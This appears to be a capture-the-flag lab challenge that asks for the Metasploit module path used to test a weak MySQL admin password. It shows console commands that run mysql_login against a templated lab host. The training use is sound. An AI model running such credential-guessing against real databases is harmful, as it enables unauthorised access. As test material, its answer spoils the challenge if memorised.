The MySQL service (port 3306) has an `admin` account, but with too simple a password. Find the Metasploit module's
**full path** that tries a credential against a MySQL server.

```
msf6 > search mysql login
msf6 > use auxiliary/scanner/mysql/mysql_login
msf6 auxiliary(scanner/mysql/mysql_login) > set RHOSTS {{ box.main.host }}
msf6 auxiliary(scanner/mysql/mysql_login) > set USERNAME admin
msf6 auxiliary(scanner/mysql/mysql_login) > set PASSWORD <find it>
msf6 auxiliary(scanner/mysql/mysql_login) > run
```

Keep the password you find: it's needed for the [next challenge](#c-ctf-metasploit-mysql).
